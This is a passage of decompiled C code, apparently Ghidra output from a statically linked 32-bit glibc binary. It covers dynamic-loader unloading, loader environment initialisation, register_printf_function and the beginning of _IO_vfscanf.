                  local_5c[iVar9] = '\x01';
                  uVar7 = *(int *)(piVar6[1] + 0x1fc) - 1;
                  if ((int)uVar7 < (int)uVar17) {
                    uVar17 = uVar7;
                  }
                }
                iVar9 = piVar6[2];
                piVar6 = piVar6 + 1;
              }
            }
            iVar9 = *(int *)(iVar12 + 0x1ec);
            if ((iVar9 != 0) && (local_70 = *(int **)(iVar12 + 0x1e8), local_70 != (int *)0x0)) {
              param_1 = (int *)0x0;
              uVar7 = uVar17;
              while( true ) {
                iVar9 = *(int *)(iVar9 + (int)param_1 * 4);
                iVar13 = *(int *)(iVar9 + 0x1fc);
                uVar17 = uVar7;
                if ((iVar13 != -1) && (local_5c[iVar13] == '\0')) {
                  local_5c[iVar13] = '\x01';
                  uVar17 = *(int *)(iVar9 + 0x1fc) - 1;
                  if ((int)uVar17 < (int)uVar7) {
                    local_70 = *(int **)(iVar12 + 0x1e8);
                  }
                  else {
                    local_70 = *(int **)(iVar12 + 0x1e8);
                    uVar17 = uVar7;
                  }
                }
                param_1 = (int *)((int)param_1 + 1);
                if (local_70 <= param_1) break;
                iVar9 = *(int *)(iVar12 + 0x1ec);
                uVar7 = uVar17;
              }
            }
            goto LAB_080be758;
          }
LAB_080be887:
          *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) = local_4c;
          *(char **)(puVar15 + iVar3 + uVar5 * -2 + -0x10) = local_5c;
          *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x14) = 0x80be8a9;
          _dl_sort_fini();
          if (local_40 != 0) {
            local_1c = local_64;
            local_18 = local_5c;
            local_48 = 0;
            uVar16 = 0;
            local_3c = 0xffffffff;
LAB_080be919:
            do {
              piVar6 = (int *)*local_1c;
              if (*local_18 == '\0') {
                if ((*(byte *)(piVar6 + 0x5f) & 8) != 0) {
                  if (((byte)_dl_debug_mask & 2) != 0) {
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) = uVar16;
                    *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x10) = local_4c;
                    *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x14) = piVar6[1];
                    *(char **)(puVar15 + iVar3 + uVar5 * -2 + -0x18) =
                         "\ncalling fini: %s [%lu]\n\n";
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80becab;
                    _dl_debug_printf();
                  }
                  if (piVar6[0x22] != 0) {
                    local_14 = *(uint *)(piVar6[0x24] + 4) >> 2;
                    iVar12 = local_14 - 1;
                    if (iVar12 != -1) {
                      param_1 = (int *)(*(int *)(piVar6[0x22] + 4) + *piVar6 + iVar12 * 4);
                      uVar17 = 0;
                      do {
                        pcVar2 = (code *)*param_1;
                        *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) = 0x80beb8f;
                        (*pcVar2)();
                        uVar17 = uVar17 + 1;
                        param_1 = param_1 + -1;
                      } while (uVar17 != local_14);
                    }
                  }
                  if (piVar6[0x15] != 0) {
                    iVar12 = *(int *)(piVar6[0x15] + 4);
                    iVar9 = *piVar6;
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) = 0x80bebaa;
                    (*(code *)(iVar12 + iVar9))();
                  }
                }
                *(byte *)((int)piVar6 + 0x17d) = *(byte *)((int)piVar6 + 0x17d) | 0x40;
                if (local_48 < local_3c) {
                  local_3c = local_48;
                  uVar16 = 1;
                }
                else {
                  uVar16 = 1;
                }
              }
              else if ((*(byte *)(piVar6 + 0x5f) & 3) == 2) {
                param_1 = (int *)piVar6[0x56];
                if ((param_1 == (int *)0x0) && (iVar12 = piVar6[0x78], iVar12 != 0)) {
                  param_1 = *(int **)(iVar12 + 4);
                  if (param_1 == (int *)0x0) {
                    iVar13 = 1;
                    iVar9 = 4;
                  }
                  else {
                    iVar13 = 1;
                    do {
                      iVar13 = iVar13 + 1;
                    } while (*(int *)(iVar12 + iVar13 * 4) != 0);
                    iVar9 = iVar13 * 4;
                  }
                  piVar6[0x56] = iVar12 + 4 + iVar9;
                  piVar6[0x57] = iVar13;
                  piVar8 = *(int **)piVar6[0x6f];
                  if (piVar8 != (int *)0x0) {
                    param_1 = piVar6 + 0x58;
                    piVar10 = (int *)piVar6[0x6f];
                    do {
                      if ((piVar8 != param_1) && (piVar8[0x29] != -1)) {
                        *piVar10 = (int)(piVar6 + 0x56);
                        break;
                      }
                      piVar8 = (int *)piVar10[1];
                      piVar10 = piVar10 + 1;
                    } while (piVar8 != (int *)0x0);
                  }
                }
                if ((piVar6[0x5a] != 0) && (*(int *)(piVar6[0x5a] + 0x1fc) != -1)) {
                  piVar6[0x5a] = 0;
                }
                if (local_48 < local_3c) {
                  local_3c = local_48;
                  local_48 = local_48 + 1;
                  local_1c = local_1c + 1;
                  local_18 = local_18 + 1;
                  if (local_40 == local_48) break;
                  goto LAB_080be919;
                }
              }
              local_48 = local_48 + 1;
              local_1c = local_1c + 1;
              local_18 = local_18 + 1;
            } while (local_40 != local_48);
            if ((char)uVar16 != '\0') {
              *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) = 0x80be98f;
              local_38 = _dl_debug_initialize();
              *(undefined4 *)(local_38 + 0xc) = 2;
              *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) = 0x80be99e;
              _dl_debug_state();
              if (local_3c < local_40) {
                local_20 = local_64 + local_3c;
                pcVar18 = local_5c + local_3c;
                local_34 = 0;
                local_41 = '\0';
                local_30 = 0;
                local_24 = 0;
                do {
                  iVar12 = *local_20;
                  if (*pcVar18 == '\0') {
                    if ((*(byte *)(iVar12 + 0x17c) & 0x10) != 0) {
                      local_58 = (int *)(&DAT_0813adf0)[local_4c * 0xb];
                      uVar17 = local_58[1];
                      local_68 = *local_58;
                      iVar9 = *local_58 + uVar17 * 4;
                      uVar7 = uVar17;
                      do {
                        uVar11 = uVar7;
                        piVar6 = (int *)(iVar9 + -4);
                        iVar9 = iVar9 + -4;
                        uVar7 = uVar11 - 1;
                      } while (iVar12 != *piVar6);
                      if (uVar11 < uVar17) {
                        local_28 = uVar11 * 4;
                        while( true ) {
                          ((undefined4 *)(local_28 + local_68))[-1] =
                               *(undefined4 *)(local_28 + local_68);
                          uVar11 = uVar11 + 1;
                          local_58 = (int *)(&DAT_0813adf0)[local_4c * 0xb];
                          uVar17 = local_58[1];
                          local_28 = local_28 + 4;
                          if (uVar17 <= uVar11) break;
                          local_68 = *local_58;
                        }
                      }
                      local_58[1] = uVar17 - 1;
                    }
                    puVar14 = _dl_tls_dtv_slotinfo_list;
                    if (*(int *)(iVar12 + 0x220) != 0) {
                      local_54 = _dl_tls_dtv_slotinfo_list;
                      if (_dl_tls_dtv_slotinfo_list != (uint *)0x0) {
                        uVar17 = *(uint *)(iVar12 + 0x230);
                        if (uVar17 < *_dl_tls_dtv_slotinfo_list) {
                          if (_dl_tls_dtv_slotinfo_list[uVar17 * 3 + 4] != 0) {
                            _dl_tls_dtv_slotinfo_list[uVar17 * 3 + 2] = _dl_tls_generation + 1;
                            puVar14[uVar17 * 3 + 4] = 0;
                          }
                          if (uVar17 != _dl_tls_max_dtv_idx) goto LAB_080bed86;
                        }
                        else {
                          local_6c = _dl_tls_dtv_slotinfo_list[1];
                          if (_dl_tls_dtv_slotinfo_list[1] != 0) {
                            *(uint *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) =
                                 (uint)(*(byte *)(iVar12 + 0x17c) >> 3 & 1);
                            *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x10) = 0x80bed4c;
                            cVar4 = remove_slotinfo();
                            if (cVar4 != '\0') goto LAB_080bed86;
                            uVar17 = *local_54;
                          }
                        }
                        local_2c = _dl_tls_static_nelem + 1;
                        puVar14 = local_54 + uVar17 * 3 + -1;
                        do {
                          if (uVar17 <= _dl_tls_static_nelem + 1) {
                            _dl_tls_max_dtv_idx = _dl_tls_static_nelem;
                            break;
                          }
                          uVar17 = uVar17 - 1;
                          puVar1 = puVar14 + 2;
                          puVar14 = puVar14 + -3;
                          _dl_tls_max_dtv_idx = uVar17;
                        } while (*puVar1 == 0);
                      }
LAB_080bed86:
                      uVar17 = *(uint *)(iVar12 + 0x22c);
                      if (uVar17 != 0) {
                        if ((local_34 == 0) || (uVar17 == local_34)) {
                          local_34 = uVar17 - *(int *)(iVar12 + 0x220);
                          if (local_30 != 0) goto LAB_080bee94;
                        }
                        else {
                          uVar7 = uVar17 - *(int *)(iVar12 + 0x220);
                          if (uVar7 != local_30) {
                            if (_dl_tls_static_used == local_30) {
                              _dl_tls_static_used = local_34;
                              local_30 = uVar17;
                              local_34 = uVar7;
                              local_41 = '\x01';
                            }
                            else if (uVar17 == _dl_tls_static_used) {
                              local_41 = '\x01';
                              _dl_tls_static_used = uVar7;
                            }
                            else {
                              if (uVar17 <= local_30) goto LAB_080bee94;
                              local_30 = uVar17;
                              local_34 = uVar7;
                              local_41 = '\x01';
                            }
                            goto LAB_080bea11;
                          }
                        }
                        local_30 = uVar17;
                      }
LAB_080bee94:
                      local_41 = '\x01';
                    }
LAB_080bea11:
                    iVar9 = *(int *)(iVar12 + 0x19c);
                    *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x14) =
                         *(int *)(iVar12 + 0x1a0) - iVar9;
                    *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) = iVar9;
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80bea29;
                    munmap(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18),
                           *(size_t *)(puVar15 + iVar3 + uVar5 * -2 + -0x14));
                    if (*(int *)(iVar12 + 0x10) == 0) {
                      (&_dl_ns)[local_4c * 0xb] = *(undefined4 *)(iVar12 + 0xc);
                    }
                    else {
                      *(undefined4 *)(*(int *)(iVar12 + 0x10) + 0xc) = *(undefined4 *)(iVar12 + 0xc)
                      ;
                    }
                    (&DAT_0813ade4)[local_4c * 0xb] = (&DAT_0813ade4)[local_4c * 0xb] + -1;
                    if (*(int *)(iVar12 + 0xc) != 0) {
                      *(undefined4 *)(*(int *)(iVar12 + 0xc) + 0x10) =
                           *(undefined4 *)(iVar12 + 0x10);
                    }
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) =
                         *(undefined4 *)(iVar12 + 0x184);
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80bea68;
                    free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                    if (*(int *)(iVar12 + 0x198) != -1) {
                      *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) = *(int *)(iVar12 + 0x198);
                      *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80bea7f;
                      free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                    }
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) =
                         *(undefined4 *)(iVar12 + 0x1ec);
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80bea90;
                    free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                    if (((byte)_dl_debug_mask & 0x40) != 0) {
                      *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) = extraout_ECX;
                      *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x10) =
                           *(undefined4 *)(iVar12 + 0x18);
                      *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x14) =
                           *(undefined4 *)(iVar12 + 4);
                      *(char **)(puVar15 + iVar3 + uVar5 * -2 + -0x18) =
                           "\nfile=%s [%lu];  destroying link map\n";
                      *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80bed01;
                      _dl_debug_printf();
                    }
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) =
                         *(undefined4 *)(iVar12 + 4);
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80beaab;
                    free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                    iVar9 = *(int *)(iVar12 + 0x1c);
                    do {
                      iVar13 = *(int *)(iVar9 + 4);
                      if (*(int *)(iVar9 + 8) == 0) {
                        *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) = iVar9;
                        *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80beacd;
                        free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                      }
                      iVar9 = iVar13;
                    } while (iVar13 != 0);
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) =
                         *(undefined4 *)(iVar12 + 0x1e0);
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80beae2;
                    free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                    if (*(int *)(iVar12 + 0x1bc) != iVar12 + 0x1a8) {
                      *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) = *(int *)(iVar12 + 0x1bc);
                      *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80beafe;
                      free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                    }
                    if (*(char *)(iVar12 + 0x17c) < '\0') {
                      *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) =
                           *(undefined4 *)(iVar12 + 0x14c);
                      *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80bebbd;
                      free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                    }
                    if (*(int *)(iVar12 + 0x188) != -1) {
                      *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) = *(int *)(iVar12 + 0x188);
                      *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80beb22;
                      free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                    }
                    if (*(int *)(iVar12 + 0x1d8) != -1) {
                      *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) = *(int *)(iVar12 + 0x1d8);
                      *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80beb39;
                      free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                    }
                    *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) = iVar12;
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80beb45;
                    free(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                    param_1 = (int *)0x0;
                  }
                  local_24 = local_24 + 1;
                  local_20 = local_20 + 1;
                  pcVar18 = pcVar18 + 1;
                } while (local_40 - local_3c != local_24);
                if (local_41 != '\0') {
                  _dl_tls_generation = _dl_tls_generation + 1;
                  if (_dl_tls_generation == 0) {
                    *(char **)(puVar15 + iVar3 + uVar5 * -2 + -0x14) =
                         "TLS generation counter wrapped!  Please report as described in <http://www.gnu.org/software/libc/bugs.html>.\n"
                    ;
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) = 2;
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80bee73;
                    _dl_dprintf();
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x18) = 0x7f;
                    *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80bee7f;
                    _exit(*(int *)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
                  }
                  if (_dl_tls_static_used == local_30) {
                    _dl_tls_static_used = local_34;
                  }
                }
              }
              *(undefined4 *)(local_38 + 0xc) = 0;
              *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) = 0x80be6a3;
              _dl_debug_state();
            }
          }
          if (dl_close_state_8181 != 2) {
            dl_close_state_8181 = 0;
            *(undefined4 **)(puVar15 + iVar3 + uVar5 * -2 + -0x18) = &_dl_load_lock;
            *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x1c) = 0x80bec80;
            pthread_mutex_unlock(*(pthread_mutex_t **)(puVar15 + iVar3 + uVar5 * -2 + -0x18));
            return;
          }
        } while( true );
      }
      dl_close_state_8181 = 2;
    }
    if (((byte)_dl_debug_mask & 0x40) != 0) {
      _dl_debug_printf("\nclosing file=%s; direct_opencount=%u\n",param_1[1],iVar12);
    }
    pthread_mutex_unlock((pthread_mutex_t *)&_dl_load_lock);
  }
  return;
}

// ---- _dl_non_dynamic_init @ 080bf08c ----

void _dl_non_dynamic_init(void)

{
  char *pcVar1;
  void *pvVar2;
  int iVar3;
  uint uVar4;
  char cVar5;
  byte bVar6;
  int *piVar7;
  uint local_18;
  char *local_14;
  
  if (_dl_pagesize == 0) {
    _dl_pagesize = getpagesize();
    pcVar1 = getenv("LD_WARN");
  }
  else {
    pcVar1 = getenv("LD_WARN");
  }
  if (pcVar1 == (char *)0x0) {
    pcVar1 = "";
  }
  _dl_verbose = (uint)(*pcVar1 != '\0');
  getenv("LD_LIBRARY_PATH");
  _dl_init_paths();
  pcVar1 = getenv("LD_BIND_NOW");
  if (pcVar1 == (char *)0x0) {
    _dl_lazy = (uint)(DAT_08119573 == '\0');
    pcVar1 = getenv("LD_BIND_NOT");
  }
  else {
    _dl_lazy = (uint)(*pcVar1 == '\0');
    pcVar1 = getenv("LD_BIND_NOT");
  }
  if (pcVar1 == (char *)0x0) {
    pcVar1 = "";
  }
  _dl_bind_not = (uint)(*pcVar1 != '\0');
  pcVar1 = getenv("LD_DYNAMIC_WEAK");
  if (pcVar1 == (char *)0x0) {
    pcVar1 = "";
  }
  _dl_dynamic_weak = (uint)(*pcVar1 == '\0');
  _dl_profile_output = getenv("LD_PROFILE_OUTPUT");
  if ((_dl_profile_output == (char *)0x0) || (*_dl_profile_output == '\0')) {
    if (__libc_enable_secure == 0) {
      _dl_profile_output = "/var/tmp";
    }
    else {
      _dl_profile_output = "/var/profile";
    }
  }
  if (__libc_enable_secure != 0) {
    pcVar1 = "GCONV_PATH";
    do {
      unsetenv(pcVar1);
      pvVar2 = rawmemchr(pcVar1,0);
      pcVar1 = (char *)((int)pvVar2 + 1);
    } while (pcVar1 < "/var/tmp");
    iVar3 = access("/etc/suid-debug",0);
    if (iVar3 != 0) {
      unsetenv("MALLOC_CHECK_");
    }
  }
  if ((_dl_platform != (char *)0x0) && (*_dl_platform == '\0')) {
    _dl_platform = (char *)0x0;
  }
  pcVar1 = getenv("LD_ASSUME_KERNEL");
  if (pcVar1 != (char *)0x0) {
    local_18 = 0;
    iVar3 = 0;
    bVar6 = 0x10;
    do {
      uVar4 = __strtoul_internal(pcVar1,&local_14,0,0);
      if ((0xfe < uVar4) || (local_14 == pcVar1)) goto LAB_080bf22e;
      if (iVar3 == 2) {
        cVar5 = *local_14;
      }
      else {
        cVar5 = *local_14;
        if ((cVar5 != '\0') && (cVar5 != '.')) goto LAB_080bf22e;
      }
      local_18 = local_18 | uVar4 << (bVar6 & 0x1f);
      if (cVar5 == '\0') break;
      iVar3 = iVar3 + 1;
      bVar6 = bVar6 - 8;
      pcVar1 = local_14 + 1;
    } while (iVar3 != 3);
    if (local_18 != 0) {
      _dl_osversion = local_18;
    }
  }
LAB_080bf22e:
  if (_dl_platform != (char *)0x0) {
    uVar4 = 0xffffffff;
    pcVar1 = _dl_platform;
    do {
      if (uVar4 == 0) break;
      uVar4 = uVar4 - 1;
      cVar5 = *pcVar1;
      pcVar1 = pcVar1 + 1;
    } while (cVar5 != '\0');
    _dl_platformlen = ~uVar4 - 1;
  }
  if ((_dl_phdr != (int *)0x0) && (_dl_phnum != 0)) {
    piVar7 = _dl_phdr;
    if (*_dl_phdr != 0x6474e551) {
      iVar3 = 0;
      do {
        iVar3 = iVar3 + 1;
        if (iVar3 == _dl_phnum) {
          return;
        }
        piVar7 = _dl_phdr + iVar3 * 8;
      } while (_dl_phdr[iVar3 * 8] != 0x6474e551);
    }
    _dl_stack_flags = piVar7[6];
  }
  return;
}

// ---- register_printf_function @ 080d3b4c ----

longlong __regparm2
register_printf_function
          (undefined4 param_1,undefined4 param_2,uint param_3,undefined4 param_4,uint param_5)

{
  int in_GS_OFFSET;
  undefined4 uVar1;
  
  if (0xff < param_3) {
    *(undefined4 *)(in_GS_OFFSET + -0x18) = 0x16;
    return CONCAT44(param_2,0xffffffff);
  }
  if (__printf_function_table == 0) {
    uVar1 = 0x100;
    __printf_arginfo_table = calloc(0x100,8);
    if (__printf_arginfo_table == (void *)0x0) {
      return CONCAT44(uVar1,0xffffffff);
    }
    __printf_function_table = (int)__printf_arginfo_table + 0x400;
  }
  *(undefined4 *)(param_3 * 4 + __printf_function_table) = param_4;
  *(uint *)(param_3 * 4 + (int)__printf_arginfo_table) = param_5;
  return (ulonglong)param_5 << 0x20;
}

// ---- _IO_vfscanf @ 080d50bc ----

/* WARNING: Instruction at (ram,0x080d559e) overlaps instruction at (ram,0x080d559d)
    */
int _IO_vfscanf(_IO_FILE *param_1,char *param_2,__gnuc_va_list param_3,int *param_4)

{
  byte *pbVar1;
  byte bVar2;
  char cVar3;
  size_t sVar4;
  undefined8 *puVar5;
  undefined1 *puVar6;
  void *pvVar7;
  undefined4 uVar8;
  int iVar9;
  undefined2 *puVar10;
  double *pdVar11;
  undefined4 *puVar12;
  float *pfVar13;
  longdouble *plVar14;
  uint *puVar15;
  undefined1 *puVar16;
  wint_t wVar17;
  byte bVar18;
  int *piVar19;
  int iVar20;
  byte bVar21;
  uint uVar22;
  char *pcVar23;
  byte *pbVar24;
  uint uVar25;
  byte *pbVar26;
  undefined1 **ppuVar27;
  char *pcVar28;
  int in_GS_OFFSET;
  bool bVar29;
  longdouble lVar30;
  undefined8 uVar31;
  undefined1 *local_248;
  uint local_244;
  byte local_23d;
  char *local_23c;
  int local_238;
  undefined8 local_234;
  uint local_22c;
  int local_228;
  byte local_221;
  int local_220;
  uint local_21c;
  uint local_218;
  int *local_214;
  undefined4 local_210;
  char local_20c;
  char local_20b;
  bool local_20a;
  char local_209;
  char *local_208;
  int local_204;
  byte *local_200;
  byte *local_1fc;
  undefined1 *local_1f8;
  int *local_1f4;
  uint local_1f0;
  int local_1ec;
  int local_1e8;
  char *local_1e4;
  char *local_1e0;
  char *local_1dc;
  int local_1d8;
  uint local_1d4;
  undefined4 local_1d0;
  int local_1cc;
  int local_1c8;
  wctrans_t local_1c4;
  int local_1c0;
  size_t local_1bc;
  uint local_1b8;
  byte *local_1b4;
  uint local_1b0;
  byte *local_1ac;
  uint local_1a8;
  byte *local_1a4;
  uint local_1a0;
  uint local_19c;
  uint local_198;
  char local_191;
  byte *local_190;
  byte *local_18c;
  byte *local_188;
  int *local_184;
  byte *local_180;
  int local_17c;
  int *local_178;
  int local_174;
  int local_170;
  uint local_16c;
  uint local_168;
  uint local_164;
  uint local_160;
  uint local_15c [3];
  undefined4 *local_150;
  uint local_14c;
  uint local_148;
  uint local_144;
  uint local_140;
  uint local_13c;
  uint local_138;
  uint local_134 [4];
  uint local_124;
  uint local_120;
  byte *local_11c;
  uint local_118;
  char *local_114;
  char *local_110;
  char *local_10c;
  char *local_108;
  char *local_104;
  char *local_100;
  char *local_fc;
  char *local_f8;
  char *local_f4;
  char *local_f0;
  char *local_ec;
  char *local_e8;
  char *local_e4;
  uint local_e0;
  uint local_dc;
  char *local_d8;
  char *local_d4;
  char *local_d0;
  char *local_cc;
  char *local_c8;
  char *local_c4;
  char *local_c0;
  uint local_bc;
  int local_b8;
  int local_b4;
  char local_ad;
  uint local_ac;
  int local_a8;
  uint local_a4;
  uint local_a0;
  int aiStack_9c [10];
  int aiStack_74 [10];
  undefined1 local_4c [16];
  code *local_3c;
  _IO_FILE *local_38;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 *local_1c;
  char *local_18;
  undefined4 *local_14;
  
  local_214 = *(int **)(in_GS_OFFSET + -0x24);
  local_a8 = *local_214;
  local_14 = (undefined4 *)param_3;
  if (param_1->__pad3 == (void *)0x0) {
    param_1->__pad3 = (void *)0xffffffff;
  }
  else if (param_1->__pad3 != (void *)0xffffffff) {
    return -1;
  }
  if ((param_1->_flags & 4U) == 0) {
    if (param_2 != (char *)0x0) {
      local_200 = *(byte **)(local_214[1] + 0x24);
      local_1fc = *(byte **)(local_214[1] + 0x28);
      if (*local_1fc == 0) {
        local_1fc = (byte *)0x0;
        local_1d8 = 0;
      }
      else {
        local_1d8 = 0;
      }
      local_3c = funlockfile;
      local_38 = param_1;
      local_3c = funlockfile;
      local_1d8 = 0;
      ppuVar27 = &local_248;
      if (-1 < (short)param_1->_flags) {
        iVar20 = *(int *)(in_GS_OFFSET + 8);
        piVar19 = (int *)param_1->_lock;
        if (iVar20 != piVar19[2]) {
          if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
            bVar29 = *piVar19 == 0;
            if (bVar29) {
              *piVar19 = 1;
            }
          }
          else {
            LOCK();
            bVar29 = *piVar19 == 0;
            if (bVar29) {
              *piVar19 = 1;
            }
            UNLOCK();
          }
          if (!bVar29) {
            __lll_mutex_lock_wait();
          }
          piVar19 = (int *)param_1->_lock;
          piVar19[2] = iVar20;
        }
        piVar19[1] = piVar19[1] + 1;
      }
      uVar31 = CONCAT44(local_234._4_4_,(undefined4)local_234);
      local_24 = 0;
      local_20 = 0;
      local_220 = 0;
      local_16c = 0;
      local_14c = 0;
      local_210 = 0;
      local_1f8 = (undefined1 *)0x0;
      local_150 = (undefined4 *)0x0;
      local_1f4 = (int *)0x0;
      local_1f0 = 0;
      local_1ec = 0;
      local_114 = (char *)0x0;
      local_e8 = (char *)0x0;
LAB_080d521b:
      do {
        local_23d = *param_2;
        pbVar26 = (byte *)param_2;
        local_234 = uVar31;
joined_r0x080d5225:
        if (local_23d == 0) {
          if (local_1ec == 0) goto LAB_080d8bc1;
          do {
            if (local_14c == 0xffffffff) {
              *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
              uVar25 = 0xffffffff;
            }
            else {
              pbVar26 = (byte *)param_1->_IO_read_ptr;
              if (pbVar26 < param_1->_IO_read_end) {
                local_14c = (uint)*pbVar26;
                param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
              }
              else {
                *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9a88;
                local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
              }
              uVar25 = local_14c;
              if (local_14c == 0xffffffff) {
                local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                uVar25 = 0xffffffff;
              }
            }
          } while ((*(byte *)(local_214[0xd] + 1 + uVar25 * 2) & 0x20) != 0);
          if (local_14c == 0xffffffff) {
LAB_080d8bc1:
            uVar25 = 0;
          }
          else {
            *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
            *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
            *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d8be1;
            _IO_sputbackc();
            uVar25 = 0;
          }
          goto LAB_080d5401;
        }
        if ((local_23d & 0x80) != 0) {
          *(undefined4 **)((int)ppuVar27 + -4) = &local_24;
          uVar25 = 0xffffffff;
          pbVar24 = pbVar26;
          do {
            if (uVar25 == 0) break;
            uVar25 = uVar25 - 1;
            bVar21 = *pbVar24;
            pbVar24 = pbVar24 + 1;
          } while (bVar21 != 0);
          *(uint *)((int)ppuVar27 + -8) = ~uVar25 - 1;
          *(byte **)((int)ppuVar27 + -0xc) = pbVar26;
          *(undefined4 *)((int)ppuVar27 + -0x10) = 0x80d536a;
          sVar4 = mbrlen(*(char **)((int)ppuVar27 + -0xc),*(size_t *)((int)ppuVar27 + -8),
                         *(mbstate_t **)((int)ppuVar27 + -4));
          if (0 < (int)sVar4) {
            uVar25 = local_16c;
            if (local_14c != 0xffffffff) goto LAB_080d5388;
            goto LAB_080d53d7;
          }
          local_23d = *pbVar26;
        }
        param_2 = (char *)(pbVar26 + 1);
        if (local_23d == 0x25) {
          local_1d4 = pbVar26[1] - 0x30;
          if (9 < pbVar26[1] - 0x30) {
            local_1d4 = 0;
            goto LAB_080d5536;
          }
          param_2 = (char *)(pbVar26 + 2);
          bVar21 = pbVar26[2];
          while (bVar21 - 0x30 < 10) {
            local_1d4 = (bVar21 - 0x30) + local_1d4 * 10;
            param_2 = (char *)((byte *)param_2 + 1);
            bVar21 = *param_2;
          }
          if (bVar21 == 0x24) {
            param_2 = (char *)((byte *)param_2 + 1);
LAB_080d5536:
            local_218 = 0;
            while (((bVar21 = *param_2, bVar21 == 0x2a || (bVar21 == 0x27)) || (bVar21 == 0x49))) {
              param_2 = (char *)((byte *)param_2 + 1);
              if (bVar21 == 0x2a) {
                local_218 = local_218 | 8;
              }
              else if (bVar21 == 0x49) {
                local_218 = local_218 | 0x400;
              }
              else if (bVar21 == 0x27) {
                local_218 = local_218 | 0x80;
              }
            }
            uVar25 = (uint)bVar21;
            if (uVar25 - 0x30 < 10) {
              local_218 = local_218 | 0x40;
              local_21c = 0;
              do {
                local_21c = (uVar25 - 0x30) + local_21c * 10;
                param_2 = (char *)((byte *)param_2 + 1);
                bVar21 = *param_2;
                uVar25 = (uint)bVar21;
              } while (uVar25 - 0x30 < 10);
              goto LAB_080d5611;
            }
LAB_080d561b:
            local_21c = 0xffffffff;
          }
          else {
            local_21c = local_1d4;
            local_218 = 0x40;
            local_1d4 = 0;
            bVar21 = *param_2;
LAB_080d5611:
            if (local_21c == 0) goto LAB_080d561b;
          }
          pbVar26 = (byte *)param_2 + 1;
          switch(bVar21) {
          case 0x4c:
          case 0x71:
